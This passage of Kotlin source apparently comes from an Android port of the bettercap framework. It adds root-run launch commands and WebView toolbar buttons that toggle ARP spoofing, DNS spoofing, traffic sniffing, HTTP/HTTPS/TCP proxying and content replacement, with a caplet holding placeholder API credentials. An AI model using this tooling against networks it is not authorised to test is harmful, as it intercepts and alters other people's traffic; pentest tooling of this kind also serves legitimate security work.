                    if (!header) return;
                    var items = header.querySelectorAll('ul.navbar-nav li.nav-item');
                    for (var i = 0; i < items.length; i++) {
                        var li = items[i];
                        var a = li.querySelector('a.nav-link') || li.querySelector('a');
                        if (!a) continue;
                        var existing = a.querySelector('.nav-text');
                        var text = '';
                        if (li.id === 'bc-btn-http-li') text = 'HTTP';
                        else if (li.id === 'bc-btn-sniff-li') text = 'Sniff';
                        else if (li.id === 'bc-btn-arp-li') text = 'ARP';
                        else if (li.id === 'bc-btn-dns-li') text = 'DNS';
                        else if (li.id === 'bc-btn-https-li') text = 'HTTPS';
                        else if (li.id === 'bc-btn-any-li') text = 'Any';
                        else if (li.id === 'bc-btn-tcp-li') text = 'TCP';
                        else if (li.id === 'bc-btn-replace-li') text = 'Replace';
                        else if (li.getAttribute('data-bc-label')) text = li.getAttribute('data-bc-label');
                        else if (existing && (existing.textContent || '').trim().length > 0) text = (existing.textContent || '').trim();
                        else text = labelFromIcon(li);

                        if (!text) {
                            var clone = li.cloneNode(true);
                            var badges = clone.querySelectorAll('.badge, .badge-pill, [class*="badge"]');
                            for (var b = 0; b < badges.length; b++) {
                                if (badges[b].parentNode) badges[b].parentNode.removeChild(badges[b]);
                            }
                            var icons = clone.querySelectorAll('i');
                            for (var j = 0; j < icons.length; j++) {
                                if (icons[j].parentNode) icons[j].parentNode.removeChild(icons[j]);
                            }
                            text = (clone.textContent || '').trim();
                        }

                        if (text) {
                            replaceLabel(a, text);
                        }
                    }
                }

                function addToolbarButtons() {
                    var header = document.querySelector('ui-main-header');
                    if (!header) return false;

                    var targetNav = findTargetNav(header);
                    if (!targetNav) return false;

                    var advancedLi = findAdvancedLi(targetNav);
                    if (!advancedLi) return false;

                    var existing = [
                        'bc-btn-http-li',
                        'bc-btn-sniff-li',
                        'bc-btn-arp-li',
                        'bc-btn-dns-li',
                        'bc-btn-https-li',
                        'bc-btn-any-li',
                        'bc-btn-tcp-li',
                        'bc-btn-replace-li'
                    ];
                    var allPresent = true;
                    for (var e = 0; e < existing.length; e++) {
                        var el = document.getElementById(existing[e]);
                        if (!el || el.getAttribute('data-bc-extra') !== 'v5' || el.parentNode !== targetNav) {
                            allPresent = false;
                            break;
                        }
                    }
                    if (allPresent) {
                        ensureAllLabels();
                        return true;
                    }

                    removeOldExtras();
                    for (var e2 = 0; e2 < existing.length; e2++) {
                        var oldEl = document.getElementById(existing[e2]);
                        if (oldEl && oldEl.parentNode) oldEl.parentNode.removeChild(oldEl);
                    }

                    var sampleLi = findSampleLi(targetNav, advancedLi);
                    if (!sampleLi) return false;
                    var sampleIcon = sampleLi.querySelector('i');
                    var prefix = iconPrefixFrom(sampleIcon);

                    var btns = [
                        { id: 'bc-btn-http-li',  icon: 'fa-exchange-alt', text: 'HTTP',  cmd: 'http.proxy',  title: 'http.proxy on/off' },
                        { id: 'bc-btn-sniff-li', icon: 'fa-eye',          text: 'Sniff', cmd: 'net.sniff',   title: 'net.sniff on/off' },
                        { id: 'bc-btn-arp-li',   icon: 'fa-crosshairs',   text: 'ARP',   cmd: 'arp.spoof',   title: 'arp.spoof on/off' },
                        { id: 'bc-btn-dns-li',   icon: 'fa-server',       text: 'DNS',   cmd: 'dns.spoof',   title: 'dns.spoof on/off' },
                        { id: 'bc-btn-https-li', icon: 'fa-lock',         text: 'HTTPS', cmd: 'https.proxy', title: 'https.proxy on/off' },
                        { id: 'bc-btn-any-li',   icon: 'fa-random',       text: 'Any',   cmd: 'any.proxy',   title: 'any.proxy on/off' },
                        { id: 'bc-btn-tcp-li',   icon: 'fa-plug',         text: 'TCP',   cmd: 'tcp.proxy',   title: 'tcp.proxy on/off' },
                        { id: 'bc-btn-replace-li', icon: 'fa-magic',      text: 'Replace', cmd: '',          title: 'Substituir conteudo (cSploit style)' }
                    ];

                    for (var b = 0; b < btns.length; b++) {
                        var def = btns[b];
                        var li = sampleLi.cloneNode(true);
                        li.id = def.id;
                        li.setAttribute('data-bc-extra', 'v5');
                        li.setAttribute('data-bc-label', def.text);
                        li.style.cursor = 'pointer';
                        removeBadges(li);

                        var a = li.querySelector('a');
                        if (!a) {
                            a = document.createElement('a');
                            a.className = 'nav-link';
                            li.appendChild(a);
                        }
                        a.setAttribute('href', '#');
                        a.title = def.title;
                        a.setAttribute('data-state', 'off');
                        if (a.classList) a.classList.remove('active');

                        replaceIcon(a, prefix, def.icon);
                        replaceLabel(a, def.text);

                        a.onclick = null;
                        (function(anchor, d){
                            anchor.addEventListener('click', function(e) {
                                e.preventDefault();
                                e.stopPropagation();
                                if (d.id === 'bc-btn-replace-li') {
                                    if (window.Android && Android.openReplaceMenu) {
                                        Android.openReplaceMenu();
                                    }
                                    return;
                                }
                                var state = anchor.getAttribute('data-state') || 'off';
                                var next = (state === 'off') ? 'on' : 'off';
                                anchor.setAttribute('data-state', next);
                                if (next === 'on') {
                                    if (anchor.classList) anchor.classList.add('bc-extra-on');
                                } else {
                                    if (anchor.classList) anchor.classList.remove('bc-extra-on');
                                }
                                sendCommand(d.cmd + ' ' + next);
                            });
                        })(a, def);

                        targetNav.insertBefore(li, advancedLi);
                    }

                    ensureAllLabels();
                    if (window.setReplaceButtonActive) {
                        window.setReplaceButtonActive($initialActive);
                    }
                    return true;
                }

                injectStyle();
                removeOldExtras();
                var attempts = 0;
                var timer = setInterval(function() {
                    if (addToolbarButtons()) {
                        clearInterval(timer);
                    } else {
                        attempts++;
                        if (attempts > 120) clearInterval(timer);
                    }
                    ensureAllLabels();
                }, 500);
            })();
        """.trimIndent()
        webView.evaluateJavascript(js, null)
    }

    private fun showLogDialog() {
        Thread {
            val res = trySuCommand("tail -100 /data/local/tmp/bettercap.log 2>/dev/null || echo '(log vazio)'")
            runOnUiThread {
                AlertDialog.Builder(this)
                    .setTitle("bettercap.log")
                    .setMessage(res.output)
                    .setPositiveButton("OK", null)
                    .show()
            }
        }.start()
    }

    private inner class ReplacementServer(port: Int, private val rootDir: File) : NanoHTTPD(port) {

        private fun mimeFromName(name: String): String {
            val n = name.lowercase(Locale.US)
            return when {
                n.endsWith(".jpg") || n.endsWith(".jpeg") -> "image/jpeg"
                n.endsWith(".png") -> "image/png"
                n.endsWith(".gif") -> "image/gif"
                n.endsWith(".webp") -> "image/webp"
                n.endsWith(".bmp") -> "image/bmp"
                n.endsWith(".svg") -> "image/svg+xml"
                n.endsWith(".mp4") || n.endsWith(".m4v") -> "video/mp4"
                n.endsWith(".webm") -> "video/webm"
                n.endsWith(".ogv") -> "video/ogg"
                n.endsWith(".mov") -> "video/quicktime"
                n.endsWith(".mkv") -> "video/x-matroska"
                n.endsWith(".3gp") -> "video/3gpp"
                n.endsWith(".js") -> "application/javascript"
                n.endsWith(".css") -> "text/css"
                n.endsWith(".html") -> "text/html"
                else -> "application/octet-stream"
            }
        }

        private fun findHeader(session: IHTTPSession, name: String): String? {
            for ((k, v) in session.headers) {
                if (k.equals(name, ignoreCase = true)) return v
            }
            return null
        }

        override fun serve(session: IHTTPSession): Response {
            var clean = session.uri.trimStart('/')
            if (clean.isEmpty()) clean = "index.html"
            if (clean.contains("..")) {
                return newFixedLengthResponse(Response.Status.NOT_FOUND, "text/plain", "Not found")
            }
            val file = File(rootDir, clean)
            if (!file.exists() || !file.isFile) {
                return newFixedLengthResponse(Response.Status.NOT_FOUND, "text/plain", "Not found")
            }
            val mime = mimeFromName(file.name)
            val total = file.length()

            if (total <= 0) {
                val empty = newFixedLengthResponse(Response.Status.OK, mime, ByteArrayInputStream(ByteArray(0)), 0L)
                empty.addHeader("Access-Control-Allow-Origin", "*")
                empty.addHeader("Accept-Ranges", "bytes")
                return empty
            }

            val rangeHeader = findHeader(session, "range")
            if (rangeHeader != null && rangeHeader.startsWith("bytes=")) {
                try {
                    val spec = rangeHeader.substringAfter("bytes=").substringBefore(",")
                    val parts = spec.split("-")
                    var start = parts.getOrNull(0)?.toLongOrNull() ?: -1L
                    var end = parts.getOrNull(1)?.toLongOrNull() ?: -1L
                    if (start < 0 && end > 0) {
                        start = (total - end).coerceAtLeast(0)
                        end = total - 1
                    } else {
                        if (start < 0) start = 0
                        if (end < 0 || end >= total) end = total - 1
                    }
                    if (start in 0 until total && end >= start && end < total) {
                        val len = end - start + 1
                        val fis = FileInputStream(file)
                        fis.channel.position(start)
                        val resp = newFixedLengthResponse(Response.Status.PARTIAL_CONTENT, mime, fis, len)
                        resp.addHeader("Content-Range", "bytes $start-$end/$total")
                        resp.addHeader("Accept-Ranges", "bytes")
                        resp.addHeader("Access-Control-Allow-Origin", "*")
                        return resp
                    }
                } catch (_: Throwable) {}
            }

            val fis = FileInputStream(file)
            val resp = newFixedLengthResponse(Response.Status.OK, mime, fis, total)
            resp.addHeader("Accept-Ranges", "bytes")
            resp.addHeader("Access-Control-Allow-Origin", "*")
            return resp
        }
    }

    private inner class AssetServer(port: Int) : NanoHTTPD(port) {
        override fun serve(session: IHTTPSession): Response {
            var path = session.uri
            if (path == "/" || path.isEmpty()) path = "/index.html"
            val clean = path.removePrefix("/")
            val mime = when {
                clean.endsWith(".html") -> "text/html"
                clean.endsWith(".js") -> "application/javascript"
                clean.endsWith(".css") -> "text/css"
                clean.endsWith(".png") -> "image/png"
                clean.endsWith(".jpg") || clean.endsWith(".jpeg") -> "image/jpeg"
                clean.endsWith(".svg") -> "image/svg+xml"
                clean.endsWith(".json") -> "application/json"
                clean.endsWith(".ico") -> "image/x-icon"
                clean.endsWith(".woff") -> "font/woff"
                clean.endsWith(".woff2") -> "font/woff2"
                clean.endsWith(".ttf") -> "font/ttf"
                clean.endsWith(".map") -> "application/json"
                else -> "application/octet-stream"
            }
            return try {
                val bytes = assets.open("ui/$clean").use { it.readBytes() }
                newFixedLengthResponse(Response.Status.OK, mime, ByteArrayInputStream(bytes), bytes.size.toLong())
            } catch (_: Throwable) {
                try {
                    val bytes = assets.open("ui/index.html").use { it.readBytes() }
                    newFixedLengthResponse(Response.Status.OK, "text/html", ByteArrayInputStream(bytes), bytes.size.toLong())
                } catch (e: Throwable) {
                    newFixedLengthResponse(Response.Status.NOT_FOUND, "text/plain", "Not found")
                }
            }
        }
    }

    private inner class MockApiServer(port: Int) : NanoHTTPD(port) {
        private fun withCors(resp: Response): Response {
            resp.addHeader("Access-Control-Allow-Origin", "*")
            resp.addHeader("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
            resp.addHeader("Access-Control-Allow-Headers", "Content-Type, Authorization")
            return resp
        }

        override fun serve(session: IHTTPSession): Response {
            if (session.method == Method.OPTIONS) {
                return withCors(newFixedLengthResponse(Response.Status.OK, "text/plain", ""))
            }
            val uri = session.uri
            return when {
                uri == "/api/session" && session.method == Method.GET ->
                    withCors(newFixedLengthResponse(Response.Status.OK, "application/json", loadMockSession()))
                uri == "/api/session" && session.method == Method.POST -> {
                    val body = HashMap<String, String>()
                    try { session.parseBody(body) } catch (_: Throwable) {}
                    withCors(newFixedLengthResponse(Response.Status.OK, "application/json", "{\"success\":true}"))
                }
                uri.startsWith("/api/events") ->
                    withCors(newFixedLengthResponse(Response.Status.OK, "application/json", "[]"))
                uri.startsWith("/api/") ->
                    withCors(newFixedLengthResponse(Response.Status.OK, "application/json", "{}"))
                else ->
                    withCors(newFixedLengthResponse(Response.Status.NOT_FOUND, "text/plain", "Not found"))
            }
        }
    }

    private fun loadMockSession(): String {
        return try {
            assets.open("mock_session.json").use { it.readBytes().toString(Charsets.UTF_8) }
        } catch (_: Throwable) {
            "{\"version\":\"2.43.0\",\"os\":\"android\",\"arch\":\"amd64\",\"active\":true,\"modules\":[],\"lan\":{\"hosts\":[]}}"
        }
    }

    private fun startMockApiServer() {
        try {
            mockApiServer?.stop()
            mockApiServer = MockApiServer(API_PORT).also { it.start(NanoHTTPD.SOCKET_READ_TIMEOUT, false) }
            Log.i(TAG, "Servidor mock da API iniciado na porta $API_PORT")
        } catch (t: Throwable) {
            Log.e(TAG, "Erro ao iniciar servidor mock da API", t)
            throw t
        }
    }

    private fun startPreviewServer() {
        try {
            previewServer?.stop()
            previewServer = AssetServer(UI_PORT).also { it.start(NanoHTTPD.SOCKET_READ_TIMEOUT, false) }
            Log.i(TAG, "Servidor de preview iniciado na porta $UI_PORT")
        } catch (t: Throwable) {
            Log.e(TAG, "Erro ao iniciar servidor de preview", t)
            throw t
        }
    }

    private fun updateSplashStatus(text: String) {
        runOnUiThread {
            val escaped = text.replace("'", "\\'")
            webView.evaluateJavascript(
                "var el=document.getElementById('status'); if(el) el.innerText='$escaped';", null
            )
        }
    }

    private fun updateSplashError(text: String) {
        runOnUiThread {
            val escaped = text.replace("'", "\\'")
            webView.evaluateJavascript(
                "var sp=document.getElementById('spinner'); if(sp) sp.style.display='none';" +
                "var el=document.getElementById('status'); if(el){ el.innerText='Erro: $escaped'; el.style.color='#ff6b6b'; }",
                null
            )
        }
    }

    private fun buildSplashHtml(): String {
        var logoDataUri = ""
        try {
            assets.open("ui/assets/images/logo.png").use { inp ->
                val bytes = inp.readBytes()
                logoDataUri = "data:image/png;base64," + Base64.encodeToString(bytes, Base64.NO_WRAP)
            }
        } catch (_: Throwable) {}

        val imgTag = if (logoDataUri.isNotEmpty())
            "<img class='logo' src='$logoDataUri' alt='Bettercap' />" else ""

        return "<!DOCTYPE html><html><head><meta charset='utf-8'>" +
                "<meta name='viewport' content='width=device-width, initial-scale=1'>" +
                "<style>" +
                "html,body{margin:0;padding:0;height:100%;background:#111315;color:#e8eaed;" +
                "font-family:monospace,sans-serif;display:flex;align-items:center;justify-content:center;}" +
                ".wrap{text-align:center;padding:24px;max-width:85%;}" +
                ".logo{width:120px;height:120px;object-fit:contain;margin-bottom:16px;}" +
                "h1{font-size:1.4rem;color:#00d492;margin:0 0 6px 0;letter-spacing:1px;}" +
                ".credit{font-size:0.95rem;color:#9aa0a6;margin-bottom:22px;}" +
                ".spinner{width:32px;height:32px;border:3px solid #2a2e33;border-top-color:#00d492;" +
                "border-radius:50%;animation:spin 1s linear infinite;margin:0 auto 14px auto;}" +
                "@keyframes spin{to{transform:rotate(360deg);}}" +
                "#status{font-size:0.9rem;color:#bdc1c6;margin-bottom:16px;}" +
                ".btn{background:#1e2127;color:#00d492;border:1px solid #00d492;padding:8px 18px;" +
                "border-radius:6px;font-family:inherit;font-size:0.85rem;cursor:pointer;margin:4px;}" +
                ".btn:active{background:#00d492;color:#111315;}" +
                ".btn-danger{background:#3a1e1e;color:#ff6b6b;border-color:#ff6b6b;}" +
                ".btn-danger:active{background:#ff6b6b;color:#111315;}" +
                "#diagOverlay{display:none;position:fixed;inset:0;background:#0d0f12;color:#e8eaed;z-index:99999;" +
                "padding:16px;overflow:auto;text-align:left;}" +
                "#diagOverlay pre{white-space:pre-wrap;word-break:break-word;font-size:0.8rem;margin:8px 0;}" +
                "</style>" +
                "<script>" +
                "function showDiag(txt){ var o=document.getElementById('diagOverlay');" +
                "document.getElementById('diagText').innerText=txt; o.style.display='block'; }" +
                "function hideDiag(){ document.getElementById('diagOverlay').style.display='none'; }" +
                "</script>" +
                "</head><body>" +
                "<div class='wrap'>" +
                imgTag +
                "<h1>Bettercap</h1>" +
                "<div class='credit'>Port Android por Fabinhojcr</div>" +
                "<div id='spinner' class='spinner'></div>" +
                "<div id='status'>Preparando ambiente...</div>" +
                "<div>" +
                "<button class='btn' onclick='Android.openLog()'>Ver log</button>" +
                "<button class='btn' onclick='Android.runDiag()'>Diagnostico root</button>" +
                "<button class='btn btn-danger' onclick='Android.closeApp()'>Fechar app</button>" +
                "</div>" +
                "</div>" +
                "<div id='diagOverlay'>" +
                "<button class='btn' onclick='hideDiag()'>Voltar</button>" +
                "<pre id='diagText'></pre>" +
                "</div>" +
                "</body></html>"
    }

    private fun copyAssetDir(assetPath: String, destDir: File) {
        val children = assets.list(assetPath) ?: return
        if (children.isEmpty()) {
            destDir.parentFile?.mkdirs()
            assets.open(assetPath).use { inp -> destDir.outputStream().use { out -> inp.copyTo(out) } }
        } else {
            destDir.mkdirs()
            for (child in children) copyAssetDir("$assetPath/$child", File(destDir, child))
        }
    }

    private fun pickBinaryAsset(): String {
        for (abi in Build.SUPPORTED_ABIS) {
            when {
                abi.startsWith("arm64") -> return "bettercap_android_arm64"
                abi.startsWith("x86_64") -> return "bettercap_android_x86_64"
            }
        }
        throw RuntimeException("ABI nao suportada: " + Build.SUPPORTED_ABIS.joinToString())
    }

    private fun startBettercap(): Boolean {
        val assetName = pickBinaryAsset()
        val cacheBin = File(cacheDir, assetName)
        assets.open(assetName).use { inp -> cacheBin.outputStream().use { out -> inp.copyTo(out) } }
        cacheBin.setExecutable(true, false)

        val cacheUi = File(cacheDir, "ui")
        cacheUi.deleteRecursively()
        copyAssetDir("ui", cacheUi)

        val caplet = File(cacheDir, "bettercap-ui.cap")
        caplet.writeText(
            "set api.rest.address 127.0.0.1\n" +
            "set api.rest.port $API_PORT\n" +
            "set api.rest.username user\n" +
            "set api.rest.password pass\n" +
            "set http.server.address 127.0.0.1\n" +
            "set http.server.port $UI_PORT\n" +
            "set http.server.path /data/local/tmp/ui\n" +
            "set net.show.sort ip asc\n" +
            "set https.server.certificate /data/local/tmp/bettercap-httpd.cert.pem\n" +
            "set https.server.key /data/local/tmp/bettercap-httpd.key.pem\n" +
            "set https.proxy.certificate /data/local/tmp/bettercap-ca.cert.pem\n" +
            "set https.proxy.key /data/local/tmp/bettercap-ca.key.pem\n" +
            "set dns.proxy.certificate /data/local/tmp/bettercap-ca.cert.pem\n" +
            "set dns.proxy.key /data/local/tmp/bettercap-ca.key.pem\n" +
            "set zerogod.advertise.certificate /data/local/tmp/bettercap-zerogod.cert.pem\n" +
            "set zerogod.advertise.key /data/local/tmp/bettercap-zerogod.key.pem\n" +
            "set wifi.handshakes.file /data/local/tmp/bettercap-wifi-handshakes.pcap\n" +
            "api.rest on\n" +
            "http.server on\n"
        )

        val cmd = "pkill -9 -x bettercap 2>/dev/null || true; " +
                "sleep 2; " +
                "mkdir -p /data/local/tmp/home /data/local/tmp/caplets /data/local/tmp/ui 2>/dev/null || true; " +
                "rm -f /data/local/tmp/bettercap 2>/dev/null || true; " +
                "rm -rf /data/local/tmp/ui 2>/dev/null || true; " +
                "cp ${cacheBin.absolutePath} /data/local/tmp/bettercap && " +
                "chmod 700 /data/local/tmp/bettercap && " +
                "cp -r ${cacheUi.absolutePath} /data/local/tmp/ui && " +
                "chmod -R 755 /data/local/tmp/ui && " +
                "cp ${caplet.absolutePath} /data/local/tmp/bettercap-ui.cap && " +
                "cd /data/local/tmp && " +
                "export HOME=/data/local/tmp/home && " +
                "/data/local/tmp/bettercap -version || { echo EXEC_FAIL; exit 1; }; " +
                "GW=\$(ip route 2>/dev/null | awk '/^default/ {print \$3; exit}'); " +
                "[ -z \"\$GW\" ] && GW=192.168.1.1; " +
                "echo \"gateway=\$GW\" > /data/local/tmp/bettercap.log; " +
                "( /data/local/tmp/bettercap -no-history -caplets-path /data/local/tmp/caplets -gateway-override \$GW -caplet /data/local/tmp/bettercap-ui.cap >> /data/local/tmp/bettercap.log 2>&1 < /dev/null & ) && " +
                "echo started"

        val res = trySuCommand(cmd)
        Log.i(TAG, "asset=$assetName suRes ok=${res.ok} bin=${res.binary} exit=${res.exit} output=${res.output}")
        if (!res.ok) {
            lastStartupError = "su falhou (bin=${res.binary}, exit=${res.exit}): ${res.output.trim()}"
            return false
        }
        if (!res.output.contains("started")) {
            lastStartupError = "comando nao retornou 'started': ${res.output.trim()}"
            return false
        }
        return true
    }

    private fun waitForPort(port: Int, timeoutMs: Long): Boolean {
        val deadline = System.currentTimeMillis() + timeoutMs
        while (System.currentTimeMillis() < deadline) {
            try {
                Socket("127.0.0.1", port).use { return true }
            } catch (_: Exception) { Thread.sleep(250) }
        }
        return false
    }
}
